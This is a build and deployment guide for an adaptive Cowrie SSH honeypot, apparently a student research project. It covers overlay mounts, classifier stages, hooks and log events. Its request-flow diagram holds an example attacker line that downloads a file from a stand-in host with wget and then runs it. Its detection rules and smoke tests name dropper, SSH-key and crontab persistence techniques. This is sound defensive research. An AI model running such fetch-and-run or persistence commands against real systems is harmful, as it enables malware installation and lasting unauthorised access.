# CS4099 adaptive honeypot: build and run guide (Cowrie 3.1.2)

The adaptive honeypot runs on the **official `cowrie/cowrie:3.1.2` image**, the
one you already use. Nothing is built. A few extra `-v` mounts on your usual
`docker run` command place our files over Cowrie's own files inside the
container. The VMs need only Docker and this repo; the Cowrie clone on your
laptop is just for reference.

A lightweight classifier puts each command into a stage of the SSH botnet and
cryptomining ladder. Predefined rules arm response actions for that stage. Every
action falls back to stock Cowrie when it has nothing to do or when anything goes
wrong.

Both arms run the same image with the same mounts. Their configs differ only in
`sensor_name` and one line:

| Arm      | `[adaptive] mode` | What attackers see | What is logged |
|----------|-------------------|--------------------|----------------|
| static   | `observe`         | stock Cowrie, always | stock events + `cowrie.adaptive.*` stage labels |
| adaptive | `adaptive`        | stock Cowrie until an action is armed, then the adaptive response | stock events + `cowrie.adaptive.*` stage labels and actions |

---

## 1. Files

```
CS4099-honeypots/
├── adaptive/
│   └── cowrie.cfg              your static config + sensor_name adaptive-01 + [adaptive] mode = adaptive
├── static/
│   └── cowrie.cfg              your static config + [adaptive] mode = observe
├── shared/
│   ├── fs.pickle, userdb.txt, honeyfs/   (yours, unchanged)
│   └── cowrie-overlay/
│       ├── adaptive/           NEW package, all self-written code
│       │   ├── __init__.py
│       │   ├── rules.py        ladder, actions per stage, ATT&CK rules (data only)
│       │   ├── classifier.py   one parsed command in, ATT&CK matches out
│       │   ├── state.py        per-IP memory on disk
│       │   ├── hooks.py        the functions the edited Cowrie files call (safe fallback)
│       │   ├── commands.py     adaptive uptime, w, kill/pkill/killall, crontab, nohup
│       │   └── selftest.py     optional string-only check of the classifier
│       ├── shell/              COPIED from Cowrie 3.1.2 src/cowrie/shell, then edited
│       │   ├── realm.py  server.py  session.py  honeypot.py
│       │   └── protocol.py  pipe.py  filetransfer.py
│       └── insults/
│           └── insults.py      COPIED from Cowrie 3.1.2 src/cowrie/insults, then edited
└── docs/
    └── ADAPTIVE_BUILD_GUIDE.md this file
```

**How to read a copied file.** Each one starts with a note saying which Cowrie
file it copies. Every change sits between `# ADAPTIVE START` and
`# ADAPTIVE END`, or is a single line ending in `# ADAPTIVE`. Any stock line that
was replaced is still there as a comment after `# ORIGINAL:`. Search for
`ADAPTIVE` to see every change.

As a check, deleting the ADAPTIVE blocks and un-commenting the `ORIGINAL:`
lines gives back Cowrie 3.1.2 exactly (blank lines aside). The one exception is
a punctuation-only change in a stock comment in `filetransfer.py`, which is
marked there.

---

## 2. How it works

### 2.1 What a "hook" is

The image already contains stock Cowrie at `/cowrie/cowrie-git/src/cowrie/`.
A `-v host_file:container_file` mount puts our copy at the exact path of the stock
file, so when Cowrie runs `import cowrie.shell.protocol` it loads our copy. The
copies are stock code plus a few one-line calls into
`cowrie/adaptive/hooks.py` at key moments:

| When | Copied file | Hook |
|------|-------------|------|
| a login happens | `shell/realm.py` | remembers the client IP (no call, one assignment) |
| a channel gets its filesystem (shell, exec, SFTP) | `shell/server.py` | `on_fs_init`: give back kept files and fake processes |
| a shell or exec channel starts | `shell/protocol.py` | `on_shell_start`: log the starting stage, live /proc/loadavg |
| each parsed command is about to run | `shell/honeypot.py` | `on_command`: classify it and move the IP up the ladder |
| Cowrie picks the class that runs a command | `shell/protocol.py` | `wrap_command`: swap in the adaptive uptime/w/kill/crontab/nohup if armed |
| a file is run (`./x`, `/tmp/x`) | `shell/protocol.py` | `try_fake_exec`: fake start, or stock answer |
| a redirect writes into a saved file | `shell/pipe.py` | `private_backing`: write to a private copy (4.5) |
| an SFTP upload opens / closes | `shell/filetransfer.py` | `on_sftp_upload`, `sftp_final_path`, `on_sftp_closed` |
| a home dir is made for a new user | `shell/session.py` | not a hook: skip it if it already exists (4.6) |
| a channel closes | `insults/insults.py` | `on_channel_closing`: save the IP's files |

Each hook returns "do the stock thing" when its action is not armed, when
`[adaptive] mode` is not `adaptive`, or when anything raises.

### 2.2 The ladder

| Stage | ATT&CK evidence (v20.1) | Actions armed (this stage) | Rule ids in `rules.py` |
|-------|--------------------------|----------------------------|------------------------|
| UNCLASSIFIED | only T1059.004 (echo probes) | standard | `echo-probe` |
| DISCOVERY | T1082, T1033, T1016, T1016.001, T1049, T1057, T1083 | standard | `system-info`, `system-info-files`, `user-info`, `network-config`, `network-config-files`, `internet-check`, `public-ip-lookup`, `connections`, `processes`, `files` |
| DOWNLOAD | T1105 | keep_files | `http-download`, `tftp-download`, `ftp-download`, `scp-upload`, `echo-dropper`, `base64-dropper`, `sftp-upload` |
| EXECUTE | T1059.004 (runs a dropped file), T1496.001 | fake_exec, delay, fake_procs, keep_files | `run-dropped-file`, `miner` |
| PERSISTENCE | T1098.004, T1053.003, T1136.001, T1531 | keep_files, keep_cron | `ssh-key`, `ssh-key-lock`, `crontab-install`, `cron-files`, `add-user`, `passwd-file`, `change-password`, `shadow-file` |

Rules that apply throughout:

- **State is per source IP.** A returning IP starts at the stage it reached
  before. The stage only ever goes up.
- **Arming is cumulative.** An IP at a stage has the actions of that stage and of
  every stage below it. A bot that plants an SSH key first (PERSISTENCE) still
  gets fake_exec when it later runs its miner.
- **Unsure means no change.** If no rule matches a command, nothing is logged for
  it and nothing changes.
- **Classification happens before the command runs.** The command that moves an IP
  up the ladder already gets that stage's response. For example, `./miner` is the
  evidence for EXECUTE and is also the first command to be fake-started.
- **No delay outside fake_exec.** DISCOVERY never gets a delay, because
  verification probes are timeout-sensitive.

### 2.3 Request flow

```
attacker line, e.g.  cd /tmp; wget http://x/m && chmod +x m && ./m &
        |
        v
Cowrie bash parser (shell/bashparse.py, shell/parser.py)    STOCK: splits ; && | $( ) and redirections
        |   one simple command at a time
        v
shell/honeypot.py _run_expanded ---> hooks.on_command ---> classifier.classify ---> rules.RULES
        |          (raise the IP's stage, save state.json, log cowrie.adaptive.classify)
        v
shell/protocol.py getCommand (stock lookup) ---> hooks.wrap_command (adaptive command if armed)
        v
the command runs (running a file: protocol.scriptcmd ---> hooks.try_fake_exec)
        v
channel closes: insults.connectionLost ---> hooks.on_channel_closing (keep_files: save the tree)

next channel or session from the same IP:
shell/server.py initFileSystem ---> hooks.on_fs_init (restore the tree, put fake processes back in ps)
```

### 2.4 Safe fallback

- Every hook is wrapped in `@safe` (in `hooks.py`). An exception is logged (Docker
  log) and recorded as a `cowrie.adaptive.error` event, and the hook returns the
  "do stock" value. Cowrie never sees the error.
- Adaptive commands hand over to the stock command when they have nothing to do.
  For example, `kill 1234` on a PID that is not one of ours runs stock `kill`.
- `[adaptive] mode = off`, or no `[adaptive]` section, makes every hook return
  straight away. That is pure stock Cowrie.
- Nothing is ever executed. `try_fake_exec` reads the first 64 bytes of the file,
  compares them with Cowrie's sample binary for the persona arch
  (`data/arch/linux-x64-lsb`, the 3.1.2 default), and edits the emulated
  process list.

---

## 3. What is reused from Cowrie

| Need | Cowrie code reused | Our code |
|------|--------------------|----------|
| Split command lines (pipes, `;`, `&&`, `$(...)`, quotes, variables) | `shell/bashparse.py`, `HoneyPotShell` | none: we hook in after parsing |
| Redirect targets (`> f`, `>> f`, `2>/dev/null`) | `shell/parser.py` `parse_redirections` | `classifier.files_written` reads its output |
| Find the class that runs a command | `protocol.getCommand`, kept word for word as `_getCommandStock` | `wrap_command` only wraps its result |
| "Did the attacker bring this file?" | `honeyfs.get_tree()` / `honeyfs._find` and `download_path` | `_is_dropped` (8 lines) |
| Persona architecture | `CowrieServer.arch` and `data/arch/<arch>` sample ELF headers | a 4-byte comparison |
| ps output | `Command_ps` and the `server.process` list (`cmdoutput.json` format) | rows in the same format |
| /proc/loadavg | `HoneyPotFilesystem.generated_files` (as used for /proc/uptime) | one generator |
| uptime, w, crontab, nohup | the stock classes, subclassed | only the changed behaviour |
| kill/pkill/killall fallback | `HoneyPotCommand.exec_command` (as busybox and sudo use it) | hand over to the stock class |
| Delayed exit | `HoneyPotCommand.callLater` (cancelled on disconnect) | one line |
| Saved files | `core/artifact.temp_download_path`, sha256 naming | the same naming |
| Logging | `protocol.events.dispatch` to `cowrie.json` | `cowrie.adaptive.*` events |
| Config | `CowrieConfig` | an `[adaptive]` section |

---

## 4. What was verified in the 3.1.2 source

### 4.1 How Cowrie resets the virtual filesystem

- `shell/realm.py` creates one `CowrieServer` per login.
- Twisted creates one `SSHSessionForCowrieUser` per SSH channel (a cached
  property of each channel). Its `__init__` calls `server.initFileSystem(home)`,
  so **every shell and every exec channel** gets a new `HoneyPotFilesystem`.
  The SFTP subsystem and Telnet also call `initFileSystem`.
- `HoneyPotFilesystem` starts from `honeyfs.get_tree()`, the fs.pickle tree that
  is loaded once and shared. It copies it on the first write. So nothing survives
  a channel, which is why keep_files restores in `initFileSystem`.

### 4.2 File permissions after each transfer method

fake_exec only starts files with an execute bit, as a real kernel would.

| Method | Cowrie code | Mode of the new file | Real copy on disk |
|--------|-------------|----------------------|-------------------|
| wget, curl | `core/download.py` | 0644 | `download_path/<sha256>` |
| tftp, ftpget | `commands/tftp.py`, `ftpget.py` | 0644 | `<sha256>` |
| scp -t (upload) | `commands/scp.py` | from the scp header, e.g. `C0755` gives 0755 | `download_path_uniq/<sha256>` (default `download_path`). Without `-d` the file lands in the current directory under its own name |
| SFTP | `shell/fs.py` `open()` | the client's `permissions`, or 0777 if none | `sftp_<uuid>` temp, moved to `<sha256>` on close (4.4) |
| `>` / `>>`, `sed -i` | `shell/pipe.py` | 0644 | `redir_<uuid>` temp, renamed at channel close (4.3) |
| tee | `commands/tee.py` | 0644 | none: only the size is kept (stock) |
| tar x | `commands/tar.py` | the archive member's mode | none: Cowrie serves its stand-in ELF for executable entries |
| unzip | `commands/unzip.py` | 0644 | none |
| cp / mv | `commands/fs.py` | copied from the source | same real copy as the source |

So bots that use wget, curl, tftp, ftpget or an echo dropper must `chmod +x`
first, as on a real host. scp and SFTP uploads are often executable straight away.

### 4.3 Redirect files are renamed when the channel closes

`insults.connectionLost` renames each `redir_<uuid>` file to its sha256, or
deletes it if it is empty. It does this **before** it calls the shell's own
`connectionLost`. So the save hook is the first thing in `insults.connectionLost`.
It works out each file's final name (sha256 of its contents, the same rule) and
points the saved tree there.

### 4.4 SFTP leaves a stale link in stock Cowrie

`fs.close()` moves the upload to `<sha256>` but leaves the file entry pointing at
the old `sftp_<uuid>` name. Stock Cowrie never notices, because the next channel
starts fresh. In adaptive mode, `close()` works out the final path first and
re-points the entry.

### 4.5 Redirects write into existing saved files

`pipe.py` appends to (`>>`) or truncates (`>`) a file's existing real copy. Once
files are kept, that copy is often a saved artifact (`download_path/<sha256>`),
shared by every IP that dropped the same file. The rename at channel close would
then move it away, losing a captured payload. In adaptive mode, `private_backing`
gives the file a private copy to write to instead.

### 4.6 Duplicate home directories

For usernames not in the persona's passwd, `session.py` runs `fs.mkdir(home)` on
every channel. A kept tree already has that directory, so the edit skips mkdir
when it exists.

### 4.7 nohup, busybox, sudo

- Stock `nohup` prints its message, creates `nohup.out` and **never runs its
  argument**. With fake_exec armed, the adaptive nohup does the same and then
  fake-starts the target, with no delay (`nohup ./x &` returns at once).
- `sudo` and `busybox` look up their inner command through `getCommand`, so
  `sudo ./x` and `busybox uptime` get the adaptive versions too.
- `sh ./binary` stays stock ("cannot execute binary file"), like bash.

---

## 5. Step by step

### Step 1: Put the files in your repo

Unzip into `CS4099-honeypots`, replacing `static/cowrie.cfg` and adding the rest.
If the earlier version is still in your repo, delete it:
`shared/Dockerfile`, `adaptive/docker-compose.yml`, `static/docker-compose.yml`,
`adaptive/adaptive-section.cfg`, `static/adaptive-section.cfg`,
`shared/cowrie-overlay/src/`, `shared/cowrie-overlay/patches/`,
`shared/cowrie-overlay/README.md`.

### Step 2: Run the classifier self-test (no Docker needed)

This only matches strings against the rules. It starts nothing.

```powershell
cd shared\cowrie-overlay
python -m adaptive.selftest          # expect: 33/33 passed
```

The same test inside the official image, from the repo root (bash; in PowerShell
use `${PWD}` instead of `$(pwd)`):

```bash
docker run --rm -v "$(pwd)/shared/cowrie-overlay/adaptive:/cowrie/cowrie-git/src/cowrie/adaptive:ro" \
  cowrie/cowrie:3.1.2 -m cowrie.adaptive.selftest
```

The image's entrypoint is its Python, so `-m ...` runs the test instead of the
honeypot.

### Step 3: Check the image matches the copied files

The copies were made from Cowrie tag v3.1.2 (commit `56b2abb3`). Run this without
any overlay mounts. It prints a fingerprint of each stock file inside the image:

```bash
docker run --rm cowrie/cowrie:3.1.2 -c "import hashlib,pathlib; r='/cowrie/cowrie-git/src/cowrie/'; [print(hashlib.sha256(pathlib.Path(r+f).read_bytes()).hexdigest()[:16], f) for f in ('shell/realm.py','shell/server.py','shell/session.py','shell/honeypot.py','shell/protocol.py','shell/pipe.py','shell/filetransfer.py','insults/insults.py')]"
```

Expected:

```
6201f6c9d5bf7508 shell/realm.py
9b0f53bb494dc4a7 shell/server.py
2cd20bd6e56ddccb shell/session.py
342a470e6f6e8185 shell/honeypot.py
682454468096f43d shell/protocol.py
7e70dda4a15a0478 shell/pipe.py
16bbc60026aef430 shell/filetransfer.py
7ffc0854cc238d02 insults/insults.py
```

If they all match, our copies replace exactly the code that is in the image. If
any differ, stop and compare that file's `ORIGINAL:` lines with the image's file.

### Step 4: The run commands

These are your usual command plus nine overlay mounts. Run them from the repo root.
On each VM (bash):

```bash
O="$(pwd)/shared/cowrie-overlay"
C=/cowrie/cowrie-git/src/cowrie

# static VM
sudo docker run -d \
  --name cowrie-static \
  --restart unless-stopped \
  -p 22:2222/tcp \
  -v "$(pwd)/static/cowrie.cfg:/cowrie/cowrie-git/etc/cowrie.cfg:ro" \
  -v "$(pwd)/shared:/shared:ro" \
  -v "$O/adaptive:$C/adaptive:ro" \
  -v "$O/shell/realm.py:$C/shell/realm.py:ro" \
  -v "$O/shell/server.py:$C/shell/server.py:ro" \
  -v "$O/shell/session.py:$C/shell/session.py:ro" \
  -v "$O/shell/honeypot.py:$C/shell/honeypot.py:ro" \
  -v "$O/shell/protocol.py:$C/shell/protocol.py:ro" \
  -v "$O/shell/pipe.py:$C/shell/pipe.py:ro" \
  -v "$O/shell/filetransfer.py:$C/shell/filetransfer.py:ro" \
  -v "$O/insults/insults.py:$C/insults/insults.py:ro" \
  -v cowrie-static-var:/cowrie/cowrie-git/var \
  cowrie/cowrie:3.1.2
```

For the adaptive VM, use the same command with three changes:
`--name cowrie-adaptive`, `.../adaptive/cowrie.cfg:...`, and
`-v cowrie-adaptive-var:...`.

Notes:

- Nothing may follow the `\` at the end of a line, not even a space, or bash
  ends the command there.
- If a host path in a `-v` is wrong, Docker creates an empty folder at that path
  and the container fails at import. Check `sudo docker logs cowrie-adaptive`
  after starting.
- Single-file mounts are bound to the file as it was when the container was
  created. After `git pull` or any edit to a mounted file (including
  `cowrie.cfg`), recreate the container with `sudo docker rm -f cowrie-adaptive`
  and the run command. `docker restart` alone can keep the old file. Logs and
  state survive, because they live in the named volume.

PowerShell version for a local test on Windows (port 2222, separate names so it
never touches deployment volumes):

```powershell
$O = "${PWD}\shared\cowrie-overlay"
$C = "/cowrie/cowrie-git/src/cowrie"
docker run -d `
  --name cowrie-adaptive-test `
  -p 2222:2222/tcp `
  -v "${PWD}\adaptive\cowrie.cfg:/cowrie/cowrie-git/etc/cowrie.cfg:ro" `
  -v "${PWD}\shared:/shared:ro" `
  -v "${O}\adaptive:${C}/adaptive:ro" `
  -v "${O}\shell\realm.py:${C}/shell/realm.py:ro" `
  -v "${O}\shell\server.py:${C}/shell/server.py:ro" `
  -v "${O}\shell\session.py:${C}/shell/session.py:ro" `
  -v "${O}\shell\honeypot.py:${C}/shell/honeypot.py:ro" `
  -v "${O}\shell\protocol.py:${C}/shell/protocol.py:ro" `
  -v "${O}\shell\pipe.py:${C}/shell/pipe.py:ro" `
  -v "${O}\shell\filetransfer.py:${C}/shell/filetransfer.py:ro" `
  -v "${O}\insults\insults.py:${C}/insults/insults.py:ro" `
  -v cowrie-adaptive-test-var:/cowrie/cowrie-git/var `
  cowrie/cowrie:3.1.2
```

### Step 5: Check the overlay is live

```bash
sudo docker logs cowrie-adaptive                     # no Python tracebacks
sudo docker exec cowrie-adaptive /cowrie/cowrie-env/bin/python3 -c "from cowrie.adaptive import hooks; print(hooks.settings().mode)"
```

The second command prints `adaptive` on the adaptive container and `observe` on
the static one. It runs in a separate process and does not touch the honeypot.

### Step 6: Smoke-test locally

Use the PowerShell test container from Step 4 (port 2222). Get a harmless binary
for the persona's architecture (x86_64 Linux). Cowrie never runs it:

```powershell
docker run --rm --platform linux/amd64 -v "${PWD}:/o" debian:stable-slim cp /bin/true /o/probe
```

Upload it with `sftp` (an SFTP upload is T1105, so the IP moves to DOWNLOAD),
then open a new SSH connection with a password from `userdb.txt`:

```
sftp -P 2222 root@127.0.0.1
sftp> put probe /tmp/probe
sftp> bye
ssh -p 2222 root@127.0.0.1
```

Use `sftp`, not `scp`: Cowrie's emulated `scp -t` ignores the target path (4.2).

| Type | Adaptive arm | Static arm (observe) |
|------|--------------|----------------------|
| `ls -l /tmp/probe` | file is there (keep_files restored it) | `No such file or directory` (each channel starts fresh) |
| `uname -a` | stock output | stock output |
| `chmod +x /tmp/probe; /tmp/probe; echo $?` | short pause, then `0` | `No such file or directory`, `127` |
| `ps aux` | a `/tmp/probe` row at about 99% CPU | stock list |
| `uptime`, `cat /proc/loadavg` (wait a minute, repeat) | load climbs from 0.00 | `0.00, 0.00, 0.00` |
| `kill <pid from ps>`, then `ps aux` | row gone | (no row) |
| `mkdir -p ~/.ssh; echo "ssh-ed25519 AAAATEST lab" >> ~/.ssh/authorized_keys` | stored | stored for this channel only |
| `(crontab -l 2>/dev/null; echo "*/5 * * * * /tmp/probe") \| crontab -` | stored | stock (no output) |
| log out, log in again, `cat ~/.ssh/authorized_keys; crontab -l` | key and cron job still there | file gone, `no crontab for root` |

Read the events (the image has no shell, so copy the log out):

```powershell
docker cp cowrie-adaptive-test:/cowrie/cowrie-git/var/log/cowrie/cowrie.json .
Select-String -Path cowrie.json -Pattern '"cowrie.adaptive.'
```

You should see `cowrie.adaptive.channel` per channel, `cowrie.adaptive.classify`
for each command that matched a rule, `cowrie.adaptive.action` for fake_exec, kill,
keep_cron and keep_files, and no `cowrie.adaptive.error`. Repeat with
`static\cowrie.cfg` to see observe mode. Remove the test containers and volumes
afterwards (`docker rm -f ...`, `docker volume rm ...`).

### Step 7: Deploy to the two Azure VMs

On each VM: `git pull` the repo, `sudo docker pull cowrie/cowrie:3.1.2`, run
Step 3 once, stop and remove the old container, then run that arm's command from
Step 4 and check Step 5. The static VM runs today's container without the overlay,
so it is redeployed too. Start both arms in the same window.

**Before data collection starts, wipe the test data** (logs, downloads, per-IP
state), for example on the adaptive VM:

```bash
sudo docker rm -f cowrie-adaptive && sudo docker volume rm cowrie-adaptive-var
# then the run command again
```

To reset only the per-IP state later (stages, kept files, fake processes):

```bash
sudo docker stop cowrie-adaptive
sudo docker run --rm -v cowrie-adaptive-var:/v debian:stable-slim rm -rf /v/lib/cowrie/adaptive
sudo docker start cowrie-adaptive
```

---

## 6. Log events

All events also carry Cowrie's usual `session`, `src_ip`, `timestamp`, `sensor`,
plus `mode` (`observe` or `adaptive`).

| eventid | When | Fields |
|---------|------|--------|
| `cowrie.adaptive.channel` | a shell/exec channel starts | `stage`, `armed`, `files_restored`, `fake_procs` |
| `cowrie.adaptive.classify` | a command matched at least one rule | `input`, `writes`, `rules`, `techniques`, `command_stage`, `stage_before`, `stage`, `armed` |
| `cowrie.adaptive.action` | the adaptive arm changed a response or saved state | `action` (`fake_exec`, `kill`, `keep_cron`, `keep_files`) plus `path`, `pid`, `delay`, `arch`, `pids`, `operation`, `crontab` as relevant |
| `cowrie.adaptive.error` | a hook failed and fell back to stock | `hook`, `error` |

`armed` is always empty in observe mode. `jsonlog` writes every event, custom ids
included.

---

## 7. Design decisions

- **Cumulative arming.** An IP's armed set is the union of the stage actions up to
  its stage.
- **Fake processes persist per IP** until killed or the deployment is reset.
- **The static arm runs the classifier in observe mode**, so both arms are labelled
  by the same code.
- **Delays**: 0.2 to 1.0 s for an ordinary fake start, 1.0 to 3.0 s for a miner
  start. Nothing else is ever delayed.
- **"Dropped"** means the file is not in fs.pickle, or Cowrie saved its contents in
  `download_path`/`download_path_uniq`.
- **fake_exec needs the execute bit**, and an ELF whose class, byte order and
  machine match `data/arch/<arch>`. Anything else gets the stock answer.
  Tar-extracted executables have no real bytes in Cowrie; Cowrie serves its own
  stand-in ELF for them, so they fake-start too.
- **Fake processes use TTY pts/0.** Stock `ps` hides other TTYs unless `a` or `x`
  is given, so they would otherwise vanish from `ps -ef`.
- **Planted SSH keys persist as files only.** Public-key login stays refused, as in
  stock Cowrie.
- **crontab -l with keep_cron armed** prints `no crontab for USER` on stderr with
  exit 1, like real crontab. Stock Cowrie prints it on stdout.
- **IP identity** is the TCP peer address that Cowrie passes to the realm at login.

---

## 8. Known limitations

- **Concurrent channels from one IP** each load the kept tree when they open; the
  last one to close wins. A file uploaded over SFTP while a shell is already open
  is not visible in that shell until the next channel. Stock behaves the same.
- **Inherited stock limits:** `tee` keeps only the size, and tar/unzip keep names
  but not contents. `top` prints Cowrie's canned error. Cowrie keeps a trailing `&`
  as a plain word (the hooks strip it).
- **Unquoted hex in echo** (`echo -e \x41`) loses its backslashes in bash, so the
  echo-dropper rule only sees quoted hex. That is how bots send it.
- **IP rotation**: a botnet that changes IP between stages starts again at
  UNCLASSIFIED. NAT means attackers behind one IP share its state.
- **Disk**: one small `state.json` per IP that matched a rule, plus about 140 KB
  per IP with keep_files armed (measured with Cowrie's default fs.pickle).

---

## 9. Changing things later

- **Add or tune a rule:** edit `rules.py`, add a case to `selftest.py`, run Step 2,
  then recreate the containers.
- **Change the delays:** edit `[adaptive]` in `adaptive/cowrie.cfg` and recreate the
  adaptive container.
- **Move to a newer Cowrie:** copy the eight stock files from the new version, then
  redo each `ADAPTIVE` block. The `ORIGINAL:` lines show what each block replaced.
  Update Step 3's fingerprints.
